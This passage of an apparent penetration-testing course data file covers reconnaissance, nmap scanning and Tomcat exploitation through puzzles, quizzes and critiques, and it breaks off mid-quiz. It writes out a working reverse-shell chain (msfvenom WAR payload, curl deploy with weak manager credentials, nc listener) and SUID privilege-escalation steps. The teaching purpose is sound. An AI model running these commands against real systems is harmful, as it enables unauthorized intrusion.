/* ===== Level 3 · Advanced ===== */
"use strict";
SEC_LEVELS.push({
  "id": "l3",
  "num": 3,
  "name": "Advanced",
  "tag": "Advanced",
  "modules": [
    {
      "id": "offensive",
      "title": "Offensive Security",
      "code": "OFF",
      "skill": "Chain nmap enumeration into a working exploit path, escalate to root and write findings a client can reproduce and fix.",
      "blurb": "Recon, enumeration, exploitation, privilege escalation and reporting as one workflow.",
      "tags": "nmap osint enumeration metasploit privesc red team reporting pentest",
      "subs": [
        {
          "id": "recon",
          "title": "Reconnaissance & OSINT",
          "mins": 10,
          "puzzle": {
            "q": "Your amass run lists 14 subdomains. The client's own asset inventory lists 9. You expected the tool to miss things the client knows; instead the client is missing three hosts the internet already knows about. Which list is wrong, and what does that mismatch mean for the engagement?",
            "hint": "Ask who compiled each list, from what source, and how long ago.",
            "answer": "Neither list is wrong; they answer different questions. amass reflects what public records (CT logs, DNS history) have ever exposed; the client inventory reflects what IT currently believes exists. The three-host gap is the finding: assets that exist, resolve, and are forgotten by their own owner are the classic unmonitored entry point. Reconcile both lists before any scanning."
          },
          "analogy": {
            "model": "Passive recon is house-hunting from public records before you ever drive past the property: tax assessments, permit filings and utility connections tell you the house exists, when it was built and which rooms were added; without the owner ever seeing you on the street.",
            "breaks": "Public records are updated by a clerk with an interest in accuracy; CT logs and DNS history are updated only by whoever bothered to issue a certificate or change a record. Coverage is uneven and silently stale; a missing record may mean a hidden host or a host that never got a certificate, so absence of evidence is weak evidence here."
          },
          "practice": {
            "worked": "Building the shortlist from the artifact, narrating each move: step one, deduplicate amass output against the client inventory; three hosts appear only in CT data. Step two, resolve each: staging-old still has an A record at 203.0.113.44. Step three, grade staleness: certificate expired in 2024, meaning no renewal automation has touched it for two years. Step four, rank: vpn and gitlab are actively used (fresh certs), so staging-old goes to the top; old, resolving, undocumented. The reasoning chain is source, liveness, age, exposure; never just the hostname list.",
            "step2": "Nearly finished: you have ranked staging-old first. One judgment remains; the A record 203.0.113.44 sits in a shared cloud provider range. What must you confirm before the IP enters the active-scan shortlist, and why does the shared range change anything?",
            "step2sol": "Confirm the address still belongs to the client: cloud IPs are reassigned constantly, and historical DNS may point at an address another tenant now holds. Check who owns the IP today (provider whois, reverse DNS, matching hostname on the live certificate) before any packet; scanning a reassigned address is out-of-scope access against a third party.",
            "step3": "Half done: you have a shortlist of three stale hosts with verified addresses. Finish the deliverable: define what the ranked surface list must contain per host so the active team can start without re-doing your work.",
            "step3sol": "Per host: hostname, current resolving IP(s) with the date checked, first-seen and last-seen dates from CT and DNS history, certificate status, discovered-from source, and a one-line exposure hypothesis (staging, forgotten admin panel, abandoned API). The list is a briefing document, not a dump; each entry carries its own evidence trail so every downstream claim stays traceable.",
            "blank": "Blank slate: you have CT log access, a historical DNS subscription and the client name megacorp.example, but no authorization to send packets yet. Produce the complete passive recon worksheet for one hour of work: sources queried, expected artifact types per source, dedupe method, and the ranking rubric you will apply; written so a teammate reproduces your exact shortlist."
          },
          "critique": {
            "brief": "A junior analyst wrote this scoping summary after the recon phase. One sentence quietly sets up an out-of-scope incident.",
            "code": "Recon complete for megacorp.example.\nFindings: 14 subdomains from amass, 5 from client inventory.\nNext: nmap -p- every discovered hostname including\nthe 203.0.113.x range where most resolve.\nNote: 2 hostnames did not resolve, excluded.",
            "fix": "The third line resolves hostnames into a CIDR sweep of a shared range; that sweeps neighboring tenants, not just the client's hosts. Scope is defined by what the client owns, not by where its names historically pointed. Correct: enumerate per-hostname resolved addresses, verify each address currently belongs to the client, and scan host-by-host. The broken assumption: a resolved historical record is still the client's address."
          },
          "intro": "<p><strong>Reconnaissance</strong> maps what an organization exposes on the internet before sending a single active packet. <strong>Passive OSINT</strong> (Open-Source Intelligence) pulls data from public sources like Certificate Transparency logs, DNS history, Shodan, and job postings, often uncovering forgotten 'shadow IT' subdomains missing from official inventories.</p>",
          "artifact": {
            "caption": "amass enum -passive -d megacorp.example",
            "type": "terminal",
            "body": "[enum] Using passive data sources: crt.sh, hackertarget, dnsdumpster\n[enum] megacorp.example - 14 subdomains found\n<span class=\"kw\">vpn.megacorp.example</span>\n<span class=\"kw\">gitlab.megacorp.example</span>\n<span class=\"err\">staging-old.megacorp.example - A 203.0.113.44 (cert CN: staging-old, expires 2024)</span>\n<span class=\"cm\"># certificate transparency hit: hostname never appears in public DNS docs</span>",
            "notes": "<p><span class=\"an\">Read</span>The expired-cert staging host is the classic forgotten asset: provisioned, certified, then abandoned while still resolving. crt.sh only shows hosts that ever received a certificate, so coverage is broad; and zero packets were sent to the client.</p>"
          },
          "explain": "<div class=\"explain\"><h4>Passive vs. active recon</h4><ul><li><strong>Passive recon</strong>: collects third-party data (CT logs, WHOIS, passive DNS, GitHub leaks, job boards) without touching the target's servers.</li><li><strong>Active recon</strong>: queries the target directly (DNS zone transfers, port scans, HTTP banner grabs), leaving entries in the target's logs.</li></ul><h4>Why passive recon finds 'shadow IT'</h4><p>Whenever a team spins up a test server and grabs a free Let's Encrypt TLS certificate, that domain name is published permanently in public <strong>Certificate Transparency (CT) logs</strong>. Tools like <code>amass</code> query CT logs and passive DNS to spot forgotten staging or dev subdomains that never made it into the company's asset list.</p><h4>Common traps</h4><ul><li>Never assume a subdomain in passive OSINT is in scope for active testing; always confirm against the signed Rules of Engagement (RoE) first.</li></ul></div>",
          "simple": {
            "title": "Third-party data only",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">CT logs</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">DNS history</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">surface list</text></svg>"
          },
          "recall": "Passive OSINT maps exposed assets via CT logs, passive DNS, and public leaks without touching the target. Always check RoE scope before active probing.",
          "quiz": [
            {
              "q": "crt.sh returns staging-old.megacorp.example with a certificate that expired in 2024, and it does not resolve in current DNS. What is the best next step?",
              "o": [
                "Run a full nmap -p- sweep against the historic IP immediately",
                "Check historical DNS and certificate reuse to confirm the host still exists behind a live record",
                "Report it to the client as a critical finding now",
                "Drop it; an expired certificate means the server was decommissioned"
              ],
              "a": 1,
              "why": "Historical DNS confirms whether the asset is live before you touch it; scanning a stale record risks hitting a third party that now owns the address.",
              "d": {
                "0": "Immediate scanning feels decisive but skips ownership verification; historic IPs get reassigned, and you would send packets at a third party. The signal is verification order: confirm liveness and ownership before touching anything.",
                "2": "Reporting an unverified asset as critical burns credibility when the client checks DNS and finds nothing; staging may be gone. Record it as a lead pending verification, not a finding.",
                "3": "An expired certificate says the automation stopped, not that the server died; the host may still answer on the old address. Expiry is a staleness signal, which is exactly why the host is interesting."
              }
            },
            {
              "q": "A job posting seeks 'Kubernetes engineers, EKS experience required, Rust microservices'. During recon this is most useful for what?",
              "o": [
                "Guessing employee passwords from project names",
                "Inferring the target's cloud platform and container stack before any scanning",
                "Building an org chart of the engineering team",
                "Estimating the client's security budget"
              ],
              "a": 1,
              "why": "Postings disclose the stack the client runs; that shapes which services and misconfigurations you look for once scanning is authorized.",
              "d": {
                "0": "Postings rarely contain anything mappable to passwords; that guesswork belongs to breach dumps, not careers pages. The signal in a posting is the technology stack, which shapes later enumeration.",
                "2": "An org chart helps social-engineering scoping, but the posting names no people; it names EKS and Rust. Read it as infrastructure disclosure.",
                "3": "Budget signals live in procurement documents and earnings calls; a job posting tells you what the client runs, which is free and requires no scanning."
              }
            },
            {
              "q": "In the amass output, which line is the strongest candidate for the active-scan shortlist and why?",
              "o": [
                "vpn.megacorp.example; VPN endpoints are always internet-facing",
                "staging-old.megacorp.example; an undocumented hostname with a long-expired certificate suggests a forgotten, unmonitored asset",
                "gitlab.megacorp.example; code hosts are always high value",
                "None of them; passive results are never actionable without user confirmation"
              ],
              "a": 1,
              "why": "The artifact marks staging-old with an expired cert and no public DNS record: exactly the neglect profile that produces easy wins.",
              "d": {
                "0": "VPN endpoints are expected, monitored and usually certificate-current; being internet-facing is not the same as being neglected. The artifact's own emphasis marks a different line.",
                "2": "gitlab.megacorp.example is expected, documented and certificate-current; code hosts being high value does not make them neglected; the shortlist ranks by staleness and exposure, and the artifact marks a different line.",
                "3": "Passive results are exactly what builds the shortlist; they are actionable as leads; only active testing waits for authorization. Do not confuse actionable with authorized."
              }
            },
            {
              "q": "Historical DNS shows blog.megacorp.example once held a CNAME to a defunct SaaS vendor's bucket; and the record still resolves. Which lesson from the l2 web application module explains why this is a priority finding rather than cleanup hygiene?",
              "o": [
                "Old CNAME records slow DNS resolution for visitors; a performance hygiene item",
                "Dangling CNAMEs enable subdomain takeover: an attacker claims the vendor's abandoned endpoint and serves content on your trusted hostname; the web lesson of what a trusted host boundary implies for content, cookies and session scope",
                "CNAME records cannot point at cloud vendors, so the record is corrupted",
                "It matters only if the blog still receives visitor traffic"
              ],
              "a": 1,
              "why": "A dangling CNAME to claimable vendor infrastructure is the textbook subdomain takeover setup; attacker content served under your domain inherits cookie scope, OAuth callbacks and phishing trust.",
              "d": {
                "0": "CNAME dangling has nothing to do with resolver latency, and visitors are the lesser problem anyway; the takeover risk is about who can serve content on your name, not how fast it resolves.",
                "2": "CNAMEs to vendor endpoints are completely standard practice; the corruption is not in the record type but in the target having lapsed while the record survived.",
                "3": "Visitor count is irrelevant: the takeover value is the trusted hostname itself; cookies, OAuth callbacks, phishing credibility; regardless of how much traffic it gets."
              }
            }
          ]
        },
        {
          "id": "scanning",
          "title": "Scanning & enumeration",
          "mins": 13,
          "puzzle": {
            "q": "Two analysts scan the same host minutes apart. Analyst A runs nmap -sT and every expected port shows up. Analyst B runs nmap -sS against the same host and reports one extra port open that A's scan missed. Both scans complete without errors. What could B's scan see that A's could not?",
            "hint": "The two scan types differ in how far the TCP handshake gets; and what a stateful device does to each.",
            "answer": "A -sT scan completes the full three-way handshake, so host firewalls and connection-limiting rules treat it as a complete connection; some rate limiters or SYN-flood protections drop or delay full connects while answering bare SYNs from the kernel. The -sS scan's SYN/ACK slipped through a control that throttles completed connections. The lesson: a port result is a statement about this probe, this moment, this path; never an absolute property of the host."
          },
          "analogy": {
            "model": "Port scanning is knocking on every door of an office building to learn which rooms are occupied: a SYN scan knocks once and walks away if the door cracks open, while a connect scan opens the door fully, says hello and hangs up.",
            "breaks": "A building has one lobby and one set of doors; a host has a packet filter in front of every door that can silently drop the knock, fake an answer, or rate-limit you after the tenth door. And unlike rooms, services open and close between knocks; your map is a snapshot with a timestamp, not a floor plan."
          },
          "practice": {
            "worked": "Reading the artifact like an analyst, field by field: 22 open means a management surface exists; note the exact OpenSSH build for later CVE matching. 8081 with http-title Manager App is gold: the title line plus http-enum confirms the manager webapp is deployed and reachable. 3306 on a web host is a configuration finding on its own; databases belong on private segments. The 142-second runtime at default timing tells you the path rate-limits probes, so aggressive rescans will be loud and possibly inaccurate. Every line feeds either the shortlist or the tradecraft constraint.",
            "step2": "Nearly finished: you plan deeper enumeration against 8081. One decision left: the artifact already ran -sC. Why run targeted scripts like http-enum, http-methods and auth-category scripts against just that port rather than accepting the default-script output as complete?",
            "step2sol": "Default scripts are the safe, shallow subset; http-enum here already surfaced /manager/html, but targeted categories probe deeper: default credentials, known CVE paths, version-specific misconfigurations. Default output is a floor, not a ceiling; deeper enumeration is justified precisely because you now know this service matters.",
            "step3": "Half done: you must scan a /24 of similar web hosts without tripping the IDS. The broad-sweep decision is made: -sn discovery first, then -p 80,443,8081,8443 at -T2. Finish the plan: specify exactly what runs against hosts where those ports answer, and in what order.",
            "step3sol": "Stage two: -sV --version-light on the answering ports only, pinning builds cheaply. Stage three: targeted NSE (http-enum, http-title, ssl-cert) against web ports that answered. Stage four: manual banner checks and screenshots for the report. Each stage touches only ports that earned the packets in the previous stage; the deep pass never runs host-wide.",
            "blank": "Blank slate: write the complete two-stage nmap plan for a medical device network segment where fragile legacy services are known to crash on aggressive probing; include flags, timing, the crash-avoidance rationale for each choice, and the procedure you follow when a device stops answering mid-scan."
          },
          "critique": {
            "brief": "A tester produced this inventory summary from a single afternoon scan. One line states something the scan cannot know.",
            "code": "Host 10.10.20.15 inventory (final):\n- 22/tcp open ssh\n- 8081/tcp open http\n- 3306/tcp open mysql\n- All other 65530 ports: closed\n- Host OS: Ubuntu 22.04 (inferred from OpenSSH banner)\nScanned 14:00-14:03 with -T4.",
            "fix": "All other ports: closed is unknowable from one scan; unresponsive ports may be filtered or simply missed; only ports that answered with RST are closed, and a rescan or different probe type can change the picture. Correct: all other ports not observed open during this scan window. The broken assumption: absence of an open result is a positive statement about port state."
          },
          "intro": "<p><strong>Scanning and enumeration</strong> turn a list of IP addresses into exact open ports, software versions, and exposed admin panels. Tools like <code>nmap -sV</code> and NSE scripts reveal what is actually running so you can separate patched services from misconfigured ones.</p>",
          "artifact": {
            "caption": "nmap -sV -sC -p- 10.10.20.15 --open",
            "type": "terminal",
            "body": "Starting Nmap 7.94 ( https://nmap.org )\nPORT     STATE SERVICE VERSION\n22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu\n<span class=\"err\">8081/tcp open  http    Apache Tomcat 9.0.58</span>\n| http-title: Apache Tomcat/9.0.58 - Manager App\n| http-enum:\n|_  /manager/html: Tomcat manager\n3306/tcp open  mysql   MySQL 8.0.32\nNmap done: 1 IP address (1 host up) scanned in 142.11 seconds",
            "notes": "<p><span class=\"an\">Read</span>Tomcat 9.0.58 with the manager app reachable is the finding: the next step is testing manager credentials, then a WAR deploy. MySQL 3306 exposed on a web host is a config finding on its own, even before exploitation.</p>"
          },
          "diagram": {
            "title": "From scan to exploit path",
            "svg": "<svg viewBox=\"0 0 720 170\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"45\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"80\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">port scan</text><line x1=\"140\" y1=\"67\" x2=\"205\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"210,67 200,62 200,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"210\" y=\"45\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"270\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">version -sV</text><line x1=\"330\" y1=\"67\" x2=\"395\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"400,67 390,62 390,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"400\" y=\"45\" width=\"120\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"460\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">NSE enum</text><line x1=\"520\" y1=\"67\" x2=\"585\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"590,67 580,62 580,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"590\" y=\"45\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"645\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">exploit path</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>TCP scan types you must know</h4><ul><li><strong>SYN scan (<code>-sS</code>)</strong>: sends SYN, waits for SYN-ACK, then sends RST instead of completing the handshake. Fast and requires root/raw sockets.</li><li><strong>TCP Connect scan (<code>-sT</code>)</strong>: completes the full 3-way handshake using the OS socket API. Works without root, but leaves full connection logs on the target.</li><li><strong>Version &amp; script scans (<code>-sV</code>, <code>-sC</code>)</strong>: grabs service banners and runs safe NSE scripts to uncover exact builds (like Tomcat 9.0.65) and exposed consoles.</li></ul><h4>Why two scans can disagree</h4><p>A firewall or IPS might rate-limit or block one scanner IP, drop stealth SYN packets, or behave differently depending on source subnet. Always check scan flags, timing, and network position when comparing results.</p><h4>Common traps</h4><ul><li>A port showing <code>filtered</code> means a firewall silently dropped the probe (no reply), whereas <code>closed</code> means the host replied with TCP RST.</li></ul></div>",
          "simple": {
            "title": "Ports to shortlist",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">open ports</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">exact versions</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">test shortlist</text></svg>"
          },
          "recall": "nmap -sS sends half-open SYNs; -sT completes handshakes; -sV grabs exact versions. Filtered = firewall drop; closed = host replied RST.",
          "quiz": [
            {
              "q": "In the artifact, which finding gives you the clearest immediate next action?",
              "o": [
                "OpenSSH 8.9p1; begin username enumeration via timing analysis",
                "The Tomcat manager at /manager/html on 8081; attempt credential access, then a WAR deployment",
                "MySQL 8.0.32 on 3306; start brute-forcing root",
                "The 142-second scan time; rescan with -T5 to speed things up"
              ],
              "a": 1,
              "why": "The http-enum line shows the manager console exposed; management surfaces with credential or deploy access are the shortest path to code execution.",
              "d": {
                "0": "SSH timing-based user enumeration is slow, unreliable on modern OpenSSH and never the first move; the artifact hands you a management console with deploy rights. Follow the cheapest verified path first.",
                "2": "Brute-forcing MySQL root on a production database is the loud, disruptive option; and 3306 exposure is itself a finding to report regardless of whether any credential succeeds.",
                "3": "Rescanning faster than production tolerates adds noise and distortion; the 142 seconds already told you the path rate-limits; -T5 makes results worse, not sooner-better."
              }
            },
            {
              "q": "You must scan a production host whose IDS alerts on rapid port sweeps. Which approach enumerates best while staying quiet?",
              "o": [
                "nmap -T5 -p- so the scan finishes before the alert pipeline catches it",
                "A limited port list at -T2 with version detection only on promising open ports",
                "nmap -Pn -A --script all to finish everything in one pass",
                "A -sU scan of all ports, because IDS rules rarely cover UDP"
              ],
              "a": 1,
              "why": "Slow, targeted scans with version detection deferred to interesting ports minimize packet volume; -T5 and script-all are the noisy options.",
              "d": {
                "0": "-T5 does not outrun an alert pipeline; it guarantees one, and its aggressive retransmissions distort results on lossy links. Speed is what created the IDS problem in the first place.",
                "2": "-A --script all is the maximally noisy option in the list; every script against every port, frequently crashing fragile services; the opposite of staying quiet.",
                "3": "UDP coverage is valuable but not stealthier; a full -sU sweep is slower and often louder (ICMP rate limiting, loggable) than a tight TCP list at -T2."
              }
            },
            {
              "q": "-sV reports OpenSSH 8.9p1 Ubuntu. Why is the exact build line worth keeping verbatim in your notes?",
              "o": [
                "It determines which SSH ciphers the server will negotiate",
                "It lets you match against known CVEs and default configs for that exact build before testing anything",
                "It proves the port is not filtered by a firewall",
                "Ubuntu builds cannot be hardened, so it is an automatic finding"
              ],
              "a": 1,
              "why": "Version-to-CVE matching is the entire point of -sV; cipher negotiation and firewall state are separate questions the banner does not answer.",
              "d": {
                "0": "Cipher negotiation is decided at handshake time by configuration, not derivable from the version banner; the banner cannot tell you the ciphersuite policy.",
                "2": "Filtered-versus-open is a port-scan-phase determination made before -sV ever runs; the version string proves service identity, not path state.",
                "3": "No distribution is unhardenable; Ubuntu ships hardening baselines; a banner is a starting point for CVE matching, never an automatic finding."
              }
            },
            {
              "q": "Your -sS scan gets SYN/ACK from 8081, but your -sT connect attempt to the same port times out. Applying the three-way handshake from the l1 networking module, what does the host's behavior imply?",
              "o": [
                "The port closed between scans; rescanning is pointless",
                "Something answers raw SYNs (kernel or firewall) but full connections are dropped; a stateful device is filtering completed connections, so the port answers at packet level while real sessions cannot establish",
                "nmap's -sT implementation is broken against recent Linux kernels",
                "SYN/ACK without a completed connect means the service is UDP-based"
              ],
              "a": 1,
              "why": "Answering SYN with SYN/ACK while dropping the completed handshake is classic stateful filtering or connection-rate limiting; the port answers at the kernel level while the path blocks real sessions.",
              "d": {
                "0": "The port may well still be open; the evidence (SYN/ACK received, connect dropped) points at the path, not the port state. Rescan yes, but the correct conclusion is filtering, not futility.",
                "2": "-sT connect uses the standard socket API of every modern OS; a version-bug explanation ignores the far simpler stateful-filter explanation the evidence directly supports.",
                "3": "SYN/ACK is a TCP packet; a UDP service cannot produce one. The l1 handshake mechanics answer this directly."
              }
            }
          ]
        },
        {
          "id": "exploit",
          "title": "Exploitation fundamentals",
          "mins": 13,
          "puzzle": {
            "q": "Your WAR deploy against the Tomcat manager returns OK, your listener catches the shell; and the first command you run, id, prints uid=1002(tomcat). A teammate calls the exploit a failure: 'we wanted root'. Who is measuring the wrong thing, and what does the uid line actually give you?",
            "hint": "What did the engagement set out to prove; and what account does the vendor design the service to run as?",
            "answer": "The teammate is measuring against the wrong objective: the exploit achieved remote code execution, which was the goal, and the uid line is the starting data for post-exploitation, not a disappointment. Tomcat runs as a dedicated low-privilege service account by design, so every exploit against it lands there. The engagement question now becomes what uid 1002 can reach; which is the privilege escalation lesson's entire job."
          },
          "analogy": {
            "model": "Getting a shell as a service account is getting a temp badge at a company: you are legitimately inside the building and can walk the halls, but the badge opens only the doors your sponsor; the service; needed.",
            "breaks": "A temp badge is issued by a person who chose your access; a service account's privileges were configured once by an administrator and never reviewed since; which is why the temp badge so often opens the server room. Buildings also log badge swipes; the comparison ends where configuration drift and credential reuse begin, and those are exactly what you enumerate next."
          },
          "practice": {
            "worked": "From shell to plan, narrating each move: the artifact shell is tomcat. Move one: id and groups; know exactly what you hold before anything else. Move two: sudo -l; the single highest-yield command on a Linux foothold; the privesc lesson shows why, since a restart grant on a writable script is root. Move three: read config the account legitimately sees; Tomcat's context.xml, application properties files; for reusable credentials. Move four: network position; routes and listening sockets tell you what the service can reach that your attack box cannot. Each move takes seconds and changes state not at all.",
            "step2": "Nearly finished: your sudo -l output is clean; no NOPASSWD entries at all. One judgment remains: drawing on the l1 Linux permissions lesson, name the two file-permission situations on this host that could still hand the tomcat account root without any sudo grant.",
            "step2sol": "SUID-root binaries that are unusual or writable (find / -perm -4000, then check each against GTFOBins), and any root-owned script or service file the tomcat user can write; world-writable or tomcat-group-owned ExecStart targets, cron jobs the account can edit. Privileges granted to the file, not to the account, are the path.",
            "step3": "Half done: you have enumerated; no usable sudo grants, two SUID binaries (vim and a custom backup tool). Finish the escalation plan: order the next actions and state what evidence each produces for the report.",
            "step3sol": "First: GTFOBins check on vim; if SUID, the :!sh escape yields an effective-root shell; capture before-and-after id output as evidence. Second: inspect the custom backup tool; strings or a test invocation reveal whether it calls shells, follows relative paths or copies files with root privileges. Document both tests even when they fail: negative results bound the account's real privileges and prove thoroughness in the report.",
            "blank": "Blank slate: you hold a shell as the www-data account on a Debian host. Write your complete first-ten-minutes post-exploitation checklist; every command in order with a one-line reason; covering identity, sudo, SUID, cron, credentials in config and network position, before touching anything that changes state."
          },
          "critique": {
            "brief": "A teammate's exploitation notes claim full compromise of the web tier. One conclusion quietly outruns the evidence.",
            "code": "Exploited Tomcat manager (tomcat:s3cret).\nDeployed WAR, received reverse shell as tomcat.\nNext: pivot to database segment using the creds\nfound in context.xml.\nSTATUS: web tier fully compromised (root).",
            "fix": "A service-account shell is not root, and 'fully compromised (root)' overstates both what happened and what is proven; the shell is uid 1002 with unknown sudo rights. Correct: STATUS: code execution as the tomcat service account; privileges under enumeration. The broken assumption: that compromising the service means owning the host. Services are deliberately run with less power than the host grants; that gap is the entire privilege escalation problem."
          },
          "intro": "<p><strong>Exploitation</strong> turns a confirmed vulnerability or weak configuration into verified access. Good testers never fire random exploits blindly: they confirm the exact version, pick the safest proof-of-concept that will not crash production, and stop as soon as impact is proven.</p>",
          "artifact": {
            "caption": "searchsploit + msfvenom WAR payload against Tomcat manager",
            "type": "terminal",
            "body": "$ searchsploit tomcat manager\nApache Tomcat 9.0.x - Manager Weak Credentials | multiple/remote/\n$ msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.2 LPORT=4444 -f war -o shell.war\nPayload size: 1248 bytes\n$ curl -u tomcat:s3cret --upload-file shell.war \"http://10.10.20.15:8081/manager/text/deploy?path=/shell\"\n<span class=\"kw\">OK - Deployed application at context path /shell</span>\n$ nc -lvnp 4444\nConnection from 10.10.20.15 43712\n<span class=\"err\">uid=1002(tomcat) gid=1002(tomcat) groups=1002(tomcat)</span>",
            "notes": "<p><span class=\"an\">Read</span>Weak manager credentials (tomcat:s3cret) made this path trivial; no memory-corruption exploit was needed and the service stayed up. The shell lands as the tomcat user; the immediate question is what that account can sudo.</p>"
          },
          "explain": "<div class=\"explain\"><h4>How reliable exploitation works</h4><ol><li><strong>Confirm the target</strong>: verify exact software version, OS, and reachable endpoint (for example, an exposed Tomcat Manager accepting default credentials).</li><li><strong>Choose minimal impact</strong>: prefer a clean config abuse or safe command execution over memory-corruption exploits that can crash a production service.</li><li><strong>Verify and document</strong>: capture the exact command, response, and proof (like <code>whoami</code> or a non-destructive read) without modifying customer data.</li></ol><h4>Bind shells vs. reverse shells</h4><p>A <strong>bind shell</strong> opens a listening port on the target (often blocked by inbound firewalls). A <strong>reverse shell</strong> makes the target connect OUT to the tester's listener (often allowed on outbound ports like 443).</p><h4>Common traps</h4><ul><li>Running unverified public exploit scripts without reading the code first can crash services or contain backdoors.</li></ul></div>",
          "simple": {
            "title": "Cred to shell",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">verified flaw</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">minimal payload</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">session</text></svg>"
          },
          "recall": "Confirm the version, pick the lowest-risk working path, use reverse shells when inbound ports are blocked, and prove impact without breaking production.",
          "quiz": [
            {
              "q": "The manager accepted tomcat:s3cret. Why deploy a WAR rather than hunt a memory-corruption bug in Tomcat 9.0.58?",
              "o": [
                "WAR deployment is unauthorized, so it demonstrates more skill",
                "Valid credentials give a reliable, low-noise code-execution path; a version exploit risks crashing the service",
                "Memory-corruption exploits do not work against Java applications",
                "A WAR payload avoids leaving entries in the access log"
              ],
              "a": 1,
              "why": "Authenticated deploy is deterministic and survivable; exploit crashes destroy client goodwill and evidence. Reliability is the criterion, not novelty.",
              "d": {
                "0": "Authorization is exactly what the engagement granted; testing an exposed manager console is in-scope work; skill demonstration is not the criterion, reliability is.",
                "2": "Plenty of memory-corruption exploits exist against Java application servers, but that is beside the point; the credential path is quieter, more reliable and survivable; the choice does not depend on the other path's existence.",
                "3": "The deploy is logged in the manager and access log like everything else; WAR payloads do not evade logging, and stealth is a red team concern, not a reason to prefer one reliable path over another."
              }
            },
            {
              "q": "Your nc listener shows uid=1002(tomcat) from 10.10.20.15. What is the first post-exploitation check?",
              "o": [
                "Read /etc/shadow directly to start cracking hashes",
                "Check sudo -l and group memberships to learn what the tomcat account can reach",
                "Install a cron job for persistence",
                "Clear the Tomcat access logs to cover the deploy"
              ],
              "a": 1,
              "why": "Escalation is enumeration again: the account's sudo rules and groups define the next hop. /etc/shadow requires root you do not yet have.",
              "d": {
                "0": "/etc/shadow is root-readable only; you are uid 1002; attempting it wastes a step, and the failure itself is informative about your privilege level, which sudo -l states directly.",
                "2": "Persistence before privilege is backwards; you may lose the shell anyway on timeout (the artifact's own lesson), and cron as tomcat is trivially visible to defenders; escalate first, persist deliberately.",
                "3": "Log clearing is out of character for a cooperative pentest; the engagement wants findings the client can verify, and tampering destroys the reproducibility your report depends on."
              }
            },
            {
              "q": "Your reverse shell connects back but dies after about 60 seconds every time. Most likely cause?",
              "o": [
                "The LHOST value in the payload is wrong",
                "An egress firewall or proxy session timeout is closing the connection; try another port or a more resilient channel",
                "The payload architecture does not match the target CPU",
                "SELinux in enforcing mode on the target"
              ],
              "a": 1,
              "why": "A consistent, repeatable timeout pattern points at a network control, not payload bugs; which fail immediately, not on a timer.",
              "d": {
                "0": "A wrong LHOST kills the connection instantly; no shell at all, not a shell that dies on a timer. The consistent 60-second pattern points elsewhere.",
                "2": "Architecture mismatches fail immediately with a crash or no execution; a timer-based death is a network control's signature, not a payload's.",
